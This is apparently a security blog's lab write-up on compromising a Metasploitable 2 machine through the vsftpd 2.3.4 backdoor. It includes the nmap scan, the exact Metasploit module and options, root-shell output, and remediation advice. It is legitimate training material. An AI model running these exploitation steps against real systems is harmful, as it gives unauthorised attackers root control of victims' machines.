# thexeight888.github.io
Security write-ups and notes

---

# Metasploitable 2 — vsFTPd 2.3.4 Backdoor to Root

**Platform:** Metasploitable 2 (local lab)
**Target IP:** 192.168.56.101
**OS:** Ubuntu 8.04 (Linux 2.6.24-16-server)
**Difficulty:** Easy
**Authorization:** My own lab machine on an isolated host-only network

## 1. Reconnaissance

I scanned the target to find open ports and service versions:

```
nmap -sV 192.168.56.101
```

The scan revealed several open ports. The most relevant ones:

| Port | Service | Version |
|------|---------|---------|
| 21/tcp | ftp | vsftpd 2.3.4 |
| 22/tcp | ssh | OpenSSH 4.7p1 |
| 23/tcp | telnet | Linux telnetd |
| 80/tcp | http | Apache 2.2.8 |
| 2121/tcp | ftp | ProFTPD 1.3.1 |

## 2. Enumeration

I reviewed the exposed services and flagged the weakest ones. The clear target was **vsftpd 2.3.4** on port 21. This specific version is well known because, in 2011, its source code was tampered with and a backdoor was inserted. The trojanized version is still used for training.

## 3. Exploitation

The vsftpd 2.3.4 backdoor is triggered when a username containing a `:)` smiley is sent during FTP login. It then opens a root shell on port 6200. Metasploit automates the whole process:

```
msfconsole
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOST 192.168.56.101
set LHOST 192.168.56.103
exploit
```

The exploit succeeded:

```
[+] Backdoor has been spawned!
[*] Meterpreter session 1 opened
```

**Proof of access:**

```
getuid  -> Server username: root
id      -> uid=0(root) gid=0(root)
```

## 4. Privilege Escalation

No privilege escalation was needed. The backdoor runs with the privileges of the vsftpd service, which runs as root, so I obtained a root shell directly.

## 5. Lessons & Remediation

- **Impact:** A root shell grants full control of the machine — reading, modifying and deleting any file.
- **Root cause:** A trojanized software version shipped with a hidden backdoor.
- **Remediation:** Never run outdated or untrusted software; upgrade vsftpd to a clean version; verify downloads against official checksums.

